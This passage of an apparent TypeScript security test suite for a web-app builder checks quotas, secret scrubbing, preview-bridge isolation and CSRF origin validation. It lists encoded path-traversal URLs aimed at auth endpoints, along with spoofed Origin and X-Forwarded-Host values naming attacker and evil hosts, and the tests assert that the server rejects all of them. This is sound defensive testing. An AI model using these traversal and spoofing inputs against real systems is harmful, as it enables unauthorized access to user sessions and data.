  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  const badPrompt = await apiJson(`/api/projects/${projectId}/chat`, {
    method: 'POST',
    token: tokenP3,
    body: { prompt: 'x'.repeat(100_005) },
  });
  assert.equal(badPrompt.status, 400);

  const badMime = await apiJson(`/api/projects/${projectId}/chat`, {
    method: 'POST',
    token: tokenP3,
    body: { prompt: 'Check image', imageBase64: 'AAAA', imageMimeType: 'image/svg+xml' },
  });
  assert.equal(badMime.status, 400);

  const bigEnv = await apiJson(`/api/projects/${projectId}/env`, {
    method: 'POST',
    token: tokenP3,
    body: { key: 'BIG_VAR', value: 'v'.repeat(40_000) },
  });
  assert.equal(bigEnv.status, 400);

  // G8: ZIP import reports scrubbedFiles when secret patterns are redacted
  const zip = new JSZip();
  zip.file('index.html', '<h1>Hi</h1>');
  zip.file('config.js', 'export const KEY = "sk-proj-abcdefghijklmnopqrstuvwxyz1234567890";');
  const zipB64 = await zip.generateAsync({ type: 'base64' });
  const importRes = await apiJson('/api/projects/import-zip', {
    method: 'POST',
    token: tokenP3,
    body: { name: 'Scrubbed Import', zipBase64: zipB64 },
  });
  assert.equal(importRes.status, 201);
  assert.deepEqual(importRes.json.scrubbedFiles, ['config.js']);
  assert.ok(typeof importRes.json.warning === 'string' && importRes.json.warning.includes('config.js'));

  // S5: Undecryptable BYOK keys are explicitly reported in /api/providers/keys
  const addKey = await apiJson('/api/providers/keys', {
    method: 'POST',
    token: tokenP3,
    body: { provider: 'openai', label: 'Corrupt Test', apiKey: 'sk-test-corrupt-detect-1234', tierDeclared: 'paid' },
  });
  assert.equal(addKey.status, 201);
  const corruptKeyId = String((addKey.json.key as { id: string }).id);
  await asyncDb.run(`UPDATE provider_keys SET encrypted_key = 'v3:deadbeef:invalid_ciphertext' WHERE id = ?`, corruptKeyId);
  const keysList = await apiJson('/api/providers/keys', { token: tokenP3 });
  assert.equal(keysList.status, 200);
  assert.ok(Array.isArray(keysList.json.undecryptableKeyIds) && (keysList.json.undecryptableKeyIds as string[]).includes(corruptKeyId));
  assert.ok(typeof keysList.json.decryptionWarning === 'string');

  // G5: Global shared-key daily cap blocks third user after global budget exhausted
  const { checkAndReserveSharedKeyQuota } = await import('./providers/sharedQuota');
  const regG5A = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'g5a@example.com', password: 'StrongPassword#2026', name: 'G5A' },
  });
  const regG5B = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'g5b@example.com', password: 'StrongPassword#2026', name: 'G5B' },
  });
  const regG5C = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'g5c@example.com', password: 'StrongPassword#2026', name: 'G5C' },
  });
  const uidA = String((regG5A.json.user as { id: string }).id);
  const uidB = String((regG5B.json.user as { id: string }).id);
  const uidC = String((regG5C.json.user as { id: string }).id);
  const testDate = new Date('2035-06-15T12:00:00Z');
  const envCaps: NodeJS.ProcessEnv = {
    CARMEN_SHARED_KEY_MAX_REQUESTS_PER_DAY: '50',
    CARMEN_SHARED_KEY_GLOBAL_MAX_REQUESTS_PER_DAY: '2',
  };
  const r1 = await checkAndReserveSharedKeyQuota(uidA, envCaps, testDate);
  const r2 = await checkAndReserveSharedKeyQuota(uidB, envCaps, testDate);
  const r3 = await checkAndReserveSharedKeyQuota(uidC, envCaps, testDate);
  assert.equal(r1.ok, true);
  assert.equal(r2.ok, true);
  assert.equal(r3.ok, false);
  assert.match(String(r3.error || ''), /global/i);
});

test('Phase 4 (A9/A11): per-user project/storage quotas return 403/413 and preview bridge enforces header allowlist, safe query, and base64 binary responses', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'phase4-quota@example.com', password: 'StrongPassword#2026', name: 'Phase4 Quota' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  const prevMaxProjects = process.env.CARMEN_MAX_PROJECTS_PER_USER;
  const prevMaxBytes = process.env.CARMEN_MAX_USER_STORAGE_BYTES;
  process.env.CARMEN_MAX_PROJECTS_PER_USER = '1';
  process.env.CARMEN_MAX_USER_STORAGE_BYTES = '8192';
  try {
    const p1 = await apiJson('/api/projects', {
      method: 'POST',
      token,
      body: { name: 'Quota Project 1', description: 'First', templateId: 'blank' },
    });
    assert.equal(p1.status, 201);
    const projectId = String((p1.json.project as { id: string }).id);

    const p2 = await apiJson('/api/projects', {
      method: 'POST',
      token,
      body: { name: 'Quota Project 2', description: 'Exceeds limit', templateId: 'blank' },
    });
    assert.equal(p2.status, 403);
    assert.equal(p2.json.code, 'PROJECT_QUOTA_EXCEEDED');

    const bigPut = await apiJson(`/api/projects/${projectId}/files`, {
      method: 'PUT',
      token,
      body: { path: 'big.txt', content: 'A'.repeat(10_000) },
    });
    assert.equal(bigPut.status, 413);
    assert.equal(bigPut.json.code, 'STORAGE_QUOTA_EXCEEDED');

    const { injectPreviewRuntimeBridge } = await import('./runtime/preview');
    const htmlWithBridge = injectPreviewRuntimeBridge(
      '<html><head></head><body>Hi</body></html>',
      projectId,
      '',
      `/preview/${projectId}/`
    );
    assert.match(htmlWithBridge, /authorization/i);
    assert.match(htmlWithBridge, /x-app-/i);
    assert.match(htmlWithBridge, /isBase64/);
    assert.match(htmlWithBridge, /kl\.indexOf\('x-carmen-'\)===0/);
  } finally {
    if (prevMaxProjects === undefined) delete process.env.CARMEN_MAX_PROJECTS_PER_USER;
    else process.env.CARMEN_MAX_PROJECTS_PER_USER = prevMaxProjects;
    if (prevMaxBytes === undefined) delete process.env.CARMEN_MAX_USER_STORAGE_BYTES;
    else process.env.CARMEN_MAX_USER_STORAGE_BYTES = prevMaxBytes;
  }
});

test('P0 Security: Backend rejects encoded /preview/* traversal, isolates /api/* from preview bridge headers, and enforces token-only bridge auth', async () => {
  resetRateLimitsForTest();
  const email = `p0-bridge-${Date.now()}@example.com`;
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email, password: 'Password123!', name: 'P0 Bridge Auditor' },
  });
  assert.equal(reg.status, 201);
  assert.ok(reg.cookieToken);
  const cookie = `carmen_session=${reg.cookieToken}`;

  const created = await apiJson('/api/projects', {
    method: 'POST',
    cookie,
    body: { name: 'P0 Preview Bridge Test', type: 'web', templateId: 'web-blank' },
  });
  assert.equal(created.status, 201);
  const projectId = String((created.json.project as { id?: string } | undefined)?.id || '');
  assert.ok(projectId);

  const detail = await apiJson(`/api/projects/${projectId}/workspace`, { cookie });
  assert.equal(detail.status, 200);
  const previewToken = String(detail.json.previewToken || '');
  assert.ok(previewToken);

  // 1a. Raw HTTP requests (no client WHATWG URL collapse) with encoded traversal on /preview/* MUST be rejected 400 BEFORE routing
  const httpMod = await import('node:http');
  const parsedBase = new URL(baseUrl);
  const rawHttpGet = (rawPath: string, headers: Record<string, string>) =>
    new Promise<{ status: number; json: { code?: string } }>((resolve, reject) => {
      const reqObj = httpMod.request(
        {
          hostname: parsedBase.hostname,
          port: Number(parsedBase.port),
          method: 'GET',
          path: rawPath,
          headers,
        },
        (resObj) => {
          let raw = '';
          resObj.setEncoding('utf8');
          resObj.on('data', (chunk) => {
            raw += chunk;
          });
          resObj.on('end', () => {
            let parsed: { code?: string } = {};
            try {
              parsed = JSON.parse(raw) as { code?: string };
            } catch {
              // ignore
            }
            resolve({ status: resObj.statusCode || 0, json: parsed });
          });
        }
      );
      reqObj.on('error', reject);
      reqObj.end();
    });

  const traversalUrls = [
    `/preview/${projectId}/api/%2e%2e/%2e%2e/%2e%2e/api/auth/me`,
    `/preview/${projectId}/api/%2E%2E/%2E%2E/%2E%2E/api/projects`,
    `/preview/${projectId}/api/%252e%252e/%252e%252e/%252e%252e/api/auth/me`,
    `/preview/${projectId}/api/items%2f..%2f..%2fapi/auth/me`,
    `/preview/${projectId}/api/items%5c..%5capi/auth/me`,
    `/preview/${projectId}/api//tasks`,
    `/preview/${projectId}/api/tasks%00`,
  ];
  for (const urlPath of traversalUrls) {
    const rawRes = await rawHttpGet(urlPath, {
      Cookie: cookie,
      'X-Carmen-Preview-Token': previewToken,
      'X-Carmen-Preview-Bridge': '1',
    });
    assert.equal(rawRes.status, 400, `Expected raw HTTP 400 for traversal URL ${urlPath}, got ${rawRes.status}`);
    assert.equal(rawRes.json.code, 'INVALID_PREVIEW_PATH');
  }

  // 1b. Even if a WHATWG fetch() client normalizes %2e%2e into /api/auth/me on the wire, /api/* bridge isolation MUST reject 403!
  const collapsedFetch = await fetch(`${baseUrl}/preview/${projectId}/api/%2e%2e/%2e%2e/%2e%2e/api/auth/me`, {
    headers: {
      Cookie: cookie,
      'X-Carmen-Preview-Token': previewToken,
      'X-Carmen-Preview-Bridge': '1',
    },
  });
  assert.equal(collapsedFetch.status, 403);
  const collapsedJson = (await collapsedFetch.json()) as { code?: string };
  assert.equal(collapsedJson.code, 'PREVIEW_BRIDGE_FORBIDDEN');

  // 2. Platform /api/* endpoints MUST hard-reject requests carrying X-Carmen-Preview-Bridge or X-Carmen-Preview-Token (even WITH valid parent carmen_session cookie!)
  const bridgeToPlatform = await fetch(`${baseUrl}/api/auth/me`, {
    headers: {
      Cookie: cookie,
      'X-Carmen-Preview-Bridge': '1',
    },
  });
  assert.equal(bridgeToPlatform.status, 403);
  const bridgeToPlatformJson = (await bridgeToPlatform.json()) as { code?: string };
  assert.equal(bridgeToPlatformJson.code, 'PREVIEW_BRIDGE_FORBIDDEN');

  const tokenToPlatform = await fetch(`${baseUrl}/api/projects`, {
    headers: {
      Cookie: cookie,
      'X-Carmen-Preview-Token': previewToken,
    },
  });
  assert.equal(tokenToPlatform.status, 403);
  const tokenToPlatformJson = (await tokenToPlatform.json()) as { code?: string };
  assert.equal(tokenToPlatformJson.code, 'PREVIEW_BRIDGE_FORBIDDEN');

  // 3. Preview bridge requests WITHOUT X-Carmen-Preview-Token MUST fail closed (401) even if parent carmen_session cookie is present
  const bridgeNoToken = await fetch(`${baseUrl}/preview/${projectId}/api/items`, {
    headers: {
      Cookie: cookie,
      'X-Carmen-Preview-Bridge': '1',
    },
  });
  assert.equal(bridgeNoToken.status, 401);
  const bridgeNoTokenJson = (await bridgeNoToken.json()) as { code?: string };
  assert.equal(bridgeNoTokenJson.code, 'PREVIEW_TOKEN_REQUIRED');

  // 4. Legitimate preview bridge request WITH X-Carmen-Preview-Token + X-Carmen-Preview-Bridge and ZERO cookies MUST succeed
  const tableRes = await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    cookie,
    body: {
      path: 'schema.sql',
      content: 'CREATE TABLE IF NOT EXISTS bridge_items (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT);',
    },
  });
  assert.equal(tableRes.status, 200);

  const validBridgePost = await fetch(`${baseUrl}/preview/${projectId}/api/bridge_items`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'X-Carmen-Preview-Token': previewToken,
      'X-Carmen-Preview-Bridge': '1',
    },
    body: JSON.stringify({ name: 'scoped-ok' }),
  });
  assert.equal(validBridgePost.status, 201);

  const validBridgeGet = await fetch(`${baseUrl}/preview/${projectId}/api/bridge_items`, {
    headers: {
      'X-Carmen-Preview-Token': previewToken,
      'X-Carmen-Preview-Bridge': '1',
    },
  });
  assert.equal(validBridgeGet.status, 200);
  const rowsJson = (await validBridgeGet.json()) as { rows?: Array<{ name: string }> };
  assert.equal(rowsJson.rows?.[0]?.name, 'scoped-ok');
});

test('CSRF Origin Validation & Reverse Proxy Compatibility (all 12 required deployment & attack scenarios)', async () => {
  resetRateLimitsForTest();
  const email = `csrf-proxy-${Date.now()}@example.com`;
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email, password: 'Password123!', name: 'CSRF Proxy Tester' },
  });
  assert.equal(reg.status, 201);
  assert.ok(reg.cookieToken, 'Registration must issue HttpOnly carmen_session cookie');
  const cookie = `carmen_session=${reg.cookieToken}`;

  const envKeys = [
    'CARMEN_TRUST_PROXY',
    'CARMEN_TRUSTED_ORIGINS',
    'APP_URL',
    'CARMEN_DOMAIN',
    'CODESPACE_NAME',
    'GITHUB_CODESPACES_PORT_FORWARDING_DOMAIN',
    'VERCEL_URL',
    'URL',
    'DEPLOY_PRIME_URL',
    'PORT',
  ] as const;
  const savedEnv: Record<string, string | undefined> = {};
  for (const k of envKeys) savedEnv[k] = process.env[k];

  const resetCsrfEnv = () => {
    for (const k of envKeys) delete process.env[k];
  };

  const cookiePost = async (headers: Record<string, string>, name = 'CSRF Test Project') => {
    const res = await fetch(`${baseUrl}/api/projects`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Cookie: cookie,
        ...headers,
      },
      body: JSON.stringify({ name, type: 'web', templateId: 'web-blank' }),
    });
    const json = (await res.json().catch(() => ({}))) as { error?: string; code?: string; project?: { id?: string } };
    return { status: res.status, json };
  };

  try {
    // 1. Same-origin request: PASS
    resetCsrfEnv();
    const sameOrigin = await cookiePost({ Origin: baseUrl }, 'Same Origin OK');
    assert.equal(sameOrigin.status, 201, `Expected 201 for same-origin, got ${sameOrigin.status}: ${JSON.stringify(sameOrigin.json)}`);

    // 2. GitHub Codespaces forwarded HTTPS origin (including default :443 port, RFC 7239 Forwarded, and CODESPACE_NAME): PASS
    resetCsrfEnv();
    const csWithPort = await cookiePost(
      {
        Origin: 'https://bug-free-space-3000.app.github.dev',
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'bug-free-space-3000.app.github.dev:443',
      },
      'Codespaces Port 443 OK'
    );
    assert.equal(csWithPort.status, 201, `Codespaces :443 forwarded origin failed: ${JSON.stringify(csWithPort.json)}`);

    const csRfc7239 = await cookiePost(
      {
        Origin: 'https://bug-free-space-3000.app.github.dev',
        Forwarded: 'for=10.0.0.1;proto=https;host="bug-free-space-3000.app.github.dev:443"',
      },
      'Codespaces RFC7239 OK'
    );
    assert.equal(csRfc7239.status, 201, `Codespaces Forwarded header failed: ${JSON.stringify(csRfc7239.json)}`);

    // Cross-codespace CSRF MUST still be blocked (NEVER bypass CSRF just because it is Codespaces!)
    const csCrossSpace = await cookiePost({
      Origin: 'https://attacker-space-3000.app.github.dev',
      'X-Forwarded-Proto': 'https',
      'X-Forwarded-Host': 'bug-free-space-3000.app.github.dev',
    });
    assert.equal(csCrossSpace.status, 403);
    assert.equal(csCrossSpace.json.code, 'CSRF_FORBIDDEN');

    // Codespaces via CODESPACE_NAME env var when proxy omits X-Forwarded-Host (container Host: 127.0.0.1:<port>)
    resetCsrfEnv();
    process.env.CODESPACE_NAME = 'dev-carmen';
    process.env.PORT = '3000';
    const csEnvOnly = await cookiePost(
      {
        Origin: 'https://dev-carmen-3000.app.github.dev',
      },
      'Codespaces Env OK'
    );
    assert.equal(csEnvOnly.status, 201, `Codespaces CODESPACE_NAME env failed: ${JSON.stringify(csEnvOnly.json)}`);

    // 3. Google AI Studio preview origin (direct forwarded + paired ais-dev <-> ais-pre): PASS
    resetCsrfEnv();
    const aisDirect = await cookiePost(
      {
        Origin: 'https://ais-dev-abc123.asia-northeast1.run.app',
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'ais-dev-abc123.asia-northeast1.run.app:443',
      },
      'AI Studio Direct OK'
    );
    assert.equal(aisDirect.status, 201, `AI Studio direct failed: ${JSON.stringify(aisDirect.json)}`);

    process.env.APP_URL = 'https://ais-dev-abc123.asia-northeast1.run.app';
    const aisPaired = await cookiePost(
      {
        Origin: 'https://ais-pre-abc123.asia-northeast1.run.app',
        'X-Forwarded-Proto': 'https',
      },
      'AI Studio Paired OK'
    );
    assert.equal(aisPaired.status, 201, `AI Studio paired origin failed: ${JSON.stringify(aisPaired.json)}`);

    // 4. Vercel deployment origin (forwarded HTTPS & VERCEL_URL env): PASS
    resetCsrfEnv();
    const vercelForwarded = await cookiePost(
      {
        Origin: 'https://carmen-prod.vercel.app',
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'carmen-prod.vercel.app:443',
      },
      'Vercel Forwarded OK'
    );
    assert.equal(vercelForwarded.status, 201, `Vercel forwarded origin failed: ${JSON.stringify(vercelForwarded.json)}`);

    resetCsrfEnv();
    process.env.VERCEL_URL = 'carmen-git-main.vercel.app';
    const vercelEnv = await cookiePost({ Origin: 'https://carmen-git-main.vercel.app' }, 'Vercel Env OK');
    assert.equal(vercelEnv.status, 201, `Vercel VERCEL_URL env failed: ${JSON.stringify(vercelEnv.json)}`);

    // 5. Netlify deployment origin (forwarded HTTPS & DEPLOY_PRIME_URL env): PASS
    resetCsrfEnv();
    const netlifyForwarded = await cookiePost(
      {
        Origin: 'https://carmen-app.netlify.app',
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'carmen-app.netlify.app',
      },
      'Netlify Forwarded OK'
    );
    assert.equal(netlifyForwarded.status, 201, `Netlify forwarded origin failed: ${JSON.stringify(netlifyForwarded.json)}`);

    resetCsrfEnv();
    process.env.DEPLOY_PRIME_URL = 'https://deploy-preview-7--carmen-app.netlify.app';
    const netlifyEnv = await cookiePost(
      { Origin: 'https://deploy-preview-7--carmen-app.netlify.app' },
      'Netlify Env OK'
    );
    assert.equal(netlifyEnv.status, 201, `Netlify DEPLOY_PRIME_URL env failed: ${JSON.stringify(netlifyEnv.json)}`);

    // 6. Allowed custom domain (via CARMEN_TRUSTED_ORIGINS, APP_URL fallback, and CARMEN_DOMAIN): PASS
    resetCsrfEnv();
    process.env.CARMEN_TRUSTED_ORIGINS = 'https://carmen.mycompany.com, https://staging.carmen.mycompany.com:443';
    const customTrusted = await cookiePost(
      { Origin: 'https://carmen.mycompany.com' },
      'Custom Trusted Origin OK'
    );
    assert.equal(customTrusted.status, 201, `Custom CARMEN_TRUSTED_ORIGINS failed: ${JSON.stringify(customTrusted.json)}`);

    resetCsrfEnv();
    process.env.APP_URL = 'https://app.custom-fallback.example:443';
    const customAppUrl = await cookiePost(
      { Origin: 'https://app.custom-fallback.example' },
      'Custom APP_URL Fallback OK'
    );
    assert.equal(customAppUrl.status, 201, `Custom APP_URL fallback failed: ${JSON.stringify(customAppUrl.json)}`);

    resetCsrfEnv();
    process.env.CARMEN_DOMAIN = 'builder.custom-domain.example';
    const customDomain = await cookiePost(
      { Origin: 'https://builder.custom-domain.example' },
      'Custom CARMEN_DOMAIN OK'
    );
    assert.equal(customDomain.status, 201, `Custom CARMEN_DOMAIN failed: ${JSON.stringify(customDomain.json)}`);

    // 7. Foreign origin: BLOCKED (even if wildcard '*' is mistakenly put in CARMEN_TRUSTED_ORIGINS)
    resetCsrfEnv();
    process.env.CARMEN_TRUSTED_ORIGINS = '*';
    const foreignOrigin = await cookiePost({ Origin: 'https://foreign-attacker.example' });
    assert.equal(foreignOrigin.status, 403);
    assert.equal(foreignOrigin.json.code, 'CSRF_FORBIDDEN');

    // 8. Origin spoofing (suffix/prefix/scheme-downgrade/null): BLOCKED
    resetCsrfEnv();
    process.env.APP_URL = 'https://carmen.mycompany.com';
    const spoofedOrigins = [
      'https://carmen.mycompany.com.evil.example',
      'https://evil-carmen.mycompany.com',
      'http://carmen.mycompany.com',
      'null',
      'https://bug-free-space-3000.app.github.dev.evil.example',
    ];
    for (const badOrigin of spoofedOrigins) {
      const spoofRes = await cookiePost({
        Origin: badOrigin,
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'carmen.mycompany.com',
      });
      assert.equal(spoofRes.status, 403, `Expected 403 for spoofed origin "${badOrigin}", got ${spoofRes.status}`);
      assert.equal(spoofRes.json.code, 'CSRF_FORBIDDEN');
    }

    // 9. X-Forwarded-Host spoofing: BLOCKED
    // 9a) Arbitrary client-spoofed X-Forwarded-Host on default server
    resetCsrfEnv();
    const xfhArbitrary = await cookiePost({
      Origin: 'https://evil-spoof.attacker.example',
      'X-Forwarded-Proto': 'https',
      'X-Forwarded-Host': 'evil-spoof.attacker.example',
    });
    assert.equal(xfhArbitrary.status, 403, 'Arbitrary spoofed X-Forwarded-Host MUST be blocked');
    assert.equal(xfhArbitrary.json.code, 'CSRF_FORBIDDEN');

    // 9b) Multi-hop client-prepended X-Forwarded-Host spoofing
    const xfhMultiHop = await cookiePost({
      Origin: 'https://evil-spoof.attacker.example',
      'X-Forwarded-Proto': 'https',
      'X-Forwarded-Host': 'evil-spoof.attacker.example, carmen-prod.vercel.app',
    });
    assert.equal(xfhMultiHop.status, 403, 'Client-prepended multi-hop X-Forwarded-Host MUST be blocked');

    // 9c) Trust proxy disabled (CARMEN_TRUST_PROXY=0) MUST completely ignore X-Forwarded-Host
    process.env.CARMEN_TRUST_PROXY = '0';
    const xfhNoTrustProxy = await cookiePost({
      Origin: 'https://bug-free-space-3000.app.github.dev',
      'X-Forwarded-Proto': 'https',
      'X-Forwarded-Host': 'bug-free-space-3000.app.github.dev',
    });
    assert.equal(xfhNoTrustProxy.status, 403, 'X-Forwarded-Host MUST be ignored when CARMEN_TRUST_PROXY=0');

    // 9d) Pinned CODESPACE_NAME MUST reject spoofed X-Forwarded-Host for another codespace
    resetCsrfEnv();
    process.env.CODESPACE_NAME = 'my-real-space';
    const xfhOtherCodespace = await cookiePost({
      Origin: 'https://evil-other-space-3000.app.github.dev',
      'X-Forwarded-Proto': 'https',
      'X-Forwarded-Host': 'evil-other-space-3000.app.github.dev',
    });
    assert.equal(xfhOtherCodespace.status, 403, 'Pinned CODESPACE_NAME MUST reject different codespace X-Forwarded-Host');

    // 10. Cookie-authenticated cross-origin POST (via Origin AND via Referer): BLOCKED
    resetCsrfEnv();
    const crossOriginPost = await cookiePost({ Origin: 'https://evil-csrf.example' });
    assert.equal(crossOriginPost.status, 403);
    const crossRefererPost = await cookiePost({ Referer: 'https://evil-csrf.example/attack.html' });
    assert.equal(crossRefererPost.status, 403);

    // 11. Missing Origin and Referer with Sec-Fetch-Site: cross-site: BLOCKED
    const missingOriginCrossSite = await cookiePost({ 'Sec-Fetch-Site': 'cross-site' });
    assert.equal(missingOriginCrossSite.status, 403);
    assert.equal(missingOriginCrossSite.json.code, 'CSRF_FORBIDDEN');

    // 12. Session authentication still works end-to-end (cookie GET /me, cookie POST, Bearer POST, logout invalidation): PASS
    resetCsrfEnv();
    const meRes = await apiJson('/api/auth/me', { cookie });
    assert.equal(meRes.status, 200);
    assert.equal((meRes.json.user as { email?: string } | undefined)?.email, email);

    const bearerPost = await apiJson('/api/projects', {
      method: 'POST',
      token: reg.cookieToken,
      origin: 'https://native-cli-or-embedded.example',
      body: { name: 'Bearer Auth OK', type: 'web', templateId: 'web-blank' },
    });
    assert.equal(bearerPost.status, 201);

    const logoutRes = await apiJson('/api/auth/logout', { method: 'POST', cookie, origin: baseUrl });
    assert.equal(logoutRes.status, 200);

    const meAfterLogout = await apiJson('/api/auth/me', { cookie });
    assert.equal(meAfterLogout.status, 401);
  } finally {
    for (const k of envKeys) {
      if (savedEnv[k] === undefined) delete process.env[k];
      else process.env[k] = savedEnv[k];
    }
  }
});

test('FIND-007: server-saved Ollama provider keys persist, return, update, and clear ollamaOptions cleanly', async () => {
  const prevAllowlist = process.env.CARMEN_LOCAL_PROVIDER_ALLOWLIST;
  process.env.CARMEN_LOCAL_PROVIDER_ALLOWLIST = 'localhost:11434';
  try {
    const email = `ollama-opts-${Date.now()}-${Math.random().toString(36).slice(2, 6)}@example.com`;
    const reg = await apiJson('/api/auth/register', {
      method: 'POST',
      body: { email, password: 'SecurePass123!', name: 'Ollama Tester' },
    });
    assert.equal(reg.status, 201);

    const createRes = await apiJson('/api/providers/keys', {
      method: 'POST',
      token: reg.cookieToken,
      body: {
        provider: 'ollama',
        label: 'Local Ollama Server Key',
        baseUrl: 'http://localhost:11434',
        tierDeclared: 'free',
        ollamaOptions: {
          num_ctx: 32768,
          temperature: 0.3,
          think: true,
          format: 'json',
        },
      },
    });
    assert.equal(createRes.status, 201);
    const createdKey = createRes.json.key as { id: string; ollamaOptions?: Record<string, unknown> };
    assert.equal(createdKey.ollamaOptions?.num_ctx, 32768);
    assert.equal(createdKey.ollamaOptions?.temperature, 0.3);
    assert.equal(createdKey.ollamaOptions?.think, true);
    assert.equal(createdKey.ollamaOptions?.format, 'json');

    // GET returns persisted ollamaOptions
    const listRes = await apiJson('/api/providers/keys', { token: reg.cookieToken });
    assert.equal(listRes.status, 200);
    const keys = listRes.json.keys as Array<{ id: string; ollamaOptions?: Record<string, unknown> }>;
    const found = keys.find((k) => k.id === createdKey.id);
    assert.equal(found?.ollamaOptions?.num_ctx, 32768);

    // PATCH updates ollamaOptions
    const patchRes = await apiJson(`/api/providers/keys/${createdKey.id}`, {
      method: 'PATCH',
      token: reg.cookieToken,
      body: { ollamaOptions: { num_ctx: 65536, top_k: 40 } },
    });
    assert.equal(patchRes.status, 200);
    const patchedKey = patchRes.json.key as { ollamaOptions?: Record<string, unknown> };
    assert.equal(patchedKey.ollamaOptions?.num_ctx, 65536);
    assert.equal(patchedKey.ollamaOptions?.top_k, 40);

    // PATCH with null clears ollamaOptions
    const clearRes = await apiJson(`/api/providers/keys/${createdKey.id}`, {
      method: 'PATCH',
      token: reg.cookieToken,
      body: { ollamaOptions: null },
    });
    assert.equal(clearRes.status, 200);
    const clearedKey = clearRes.json.key as { ollamaOptions?: Record<string, unknown> };
    assert.equal(clearedKey.ollamaOptions, undefined);
  } finally {
    if (prevAllowlist === undefined) delete process.env.CARMEN_LOCAL_PROVIDER_ALLOWLIST;
    else process.env.CARMEN_LOCAL_PROVIDER_ALLOWLIST = prevAllowlist;
  }
});

test('C-03: storage quota counts disk binary assets, enforces UTF-8 OCTET_LENGTH + copies binary assets on duplicate, reclaims quota on delete, and prevents concurrent quota bypass', async () => {
  resetRateLimitsForTest();
  const prevStorageLimit = process.env.CARMEN_MAX_USER_STORAGE_BYTES;
  // Set tight 16 KB per-user storage quota for deterministic testing
  process.env.CARMEN_MAX_USER_STORAGE_BYTES = '16384';

  try {
    const email = `quota-c03-${Date.now()}-${Math.random().toString(36).slice(2, 6)}@example.com`;
    const reg = await apiJson('/api/auth/register', {
      method: 'POST',
      body: { email, password: 'Password123!', name: 'Quota C03 User' },
    });
    assert.equal(reg.status, 201);
    const token = reg.cookieToken;

    // 1. Import a ZIP containing ~10 KB binary asset + multi-byte UTF-8 text file (~1.2 KB) -> fits under 16 KB
    const binaryPayload = Buffer.alloc(10_000, 0xab);
    const utf8Text = '🚀'.repeat(300); // 300 chars = 1,200 UTF-8 bytes (4 bytes/char)
    const zip1 = new JSZip();
    zip1.file('index.html', `<!doctype html><html><body>${utf8Text}</body></html>`);
    zip1.file('public/data/payload.bin', binaryPayload);
    const zip1B64 = (await zip1.generateAsync({ type: 'nodebuffer' })).toString('base64');

    const imp1 = await apiJson('/api/projects/import-zip', {
      method: 'POST',
      token,
      body: { name: 'Binary Quota Project 1', type: 'web', zipBase64: zip1B64 },
    });
    assert.equal(imp1.status, 201);
    const projectId = String(imp1.json.projectId);

    // 2. Second ZIP import with another 8 KB binary asset MUST fail with 413 STORAGE_QUOTA_EXCEEDED
    //    (proves disk binary assets from project 1 are counted in checkUserStorageQuota!)
    const zip2 = new JSZip();
    zip2.file('index.html', '<!doctype html><html><body>Second</body></html>');
    zip2.file('public/data/second.bin', Buffer.alloc(8_000, 0xcd));
    const zip2B64 = (await zip2.generateAsync({ type: 'nodebuffer' })).toString('base64');

    const imp2 = await apiJson('/api/projects/import-zip', {
      method: 'POST',
      token,
      body: { name: 'Binary Quota Project 2', type: 'web', zipBase64: zip2B64 },
    });
    assert.equal(imp2.status, 413, `Expected 413 when disk binary assets push total past 16 KB, got ${imp2.status}`);
    assert.equal(imp2.json.code, 'STORAGE_QUOTA_EXCEEDED');

    // 3. Duplicating project 1 (~11.2 KB) when only ~5 KB remains MUST fail with 413 STORAGE_QUOTA_EXCEEDED
    const dupFail = await apiJson(`/api/projects/${projectId}/duplicate`, {
      method: 'POST',
      token,
    });
    assert.equal(dupFail.status, 413);
    assert.equal(dupFail.json.code, 'STORAGE_QUOTA_EXCEEDED');

    // 4. Raise quota to 26 KB -> duplicate succeeds AND copies the binary asset intact to the new project
    process.env.CARMEN_MAX_USER_STORAGE_BYTES = '26624';
    const dupOk = await apiJson(`/api/projects/${projectId}/duplicate`, {
      method: 'POST',
      token,
    });
    assert.equal(dupOk.status, 201, `Expected duplicate to succeed under 26 KB quota, got ${dupOk.status}`);
    const dupProjectId = String(dupOk.json.id);

    const exportDup = await fetch(`${baseUrl}/api/projects/${dupProjectId}/export.zip`, {
      headers: { Authorization: `Bearer ${token}` },
    });
    assert.equal(exportDup.status, 200);
    const dupZip = await JSZip.loadAsync(Buffer.from(await exportDup.arrayBuffer()));
    assert.ok(dupZip.file('public/data/payload.bin'), 'Duplicated project must preserve binary assets');
    assert.deepEqual(await dupZip.file('public/data/payload.bin')!.async('nodebuffer'), binaryPayload);

    // 5. Concurrent file writes racing for the remaining ~4 KB must serialize cleanly via withUserStorageLock
    //    Each file is 2.5 KB -> strictly at most 1 of 4 parallel writes can succeed without exceeding 26 KB!
    const chunk2500 = 'a'.repeat(2_500);
    const raceResults = await Promise.all(
      [1, 2, 3, 4].map((idx) =>
        apiJson(`/api/projects/${dupProjectId}/files`, {
          method: 'PUT',
          token,
          body: { path: `src/race_${idx}.txt`, content: chunk2500 },
        })
      )
    );
    const succeeded = raceResults.filter((r) => r.status === 200).length;
    const quotaRejected = raceResults.filter((r) => r.status === 413 && r.json.code === 'STORAGE_QUOTA_EXCEEDED').length;
    assert.equal(succeeded, 1, `Expected strictly 1 concurrent write to fit in remaining quota, got ${succeeded}`);
    assert.equal(quotaRejected, 3, `Expected 3 concurrent writes to receive 413 STORAGE_QUOTA_EXCEEDED, got ${quotaRejected}`);

    // 6. Deleting duplicated project reclaims both DB and binary disk quota -> 8 KB ZIP import now succeeds
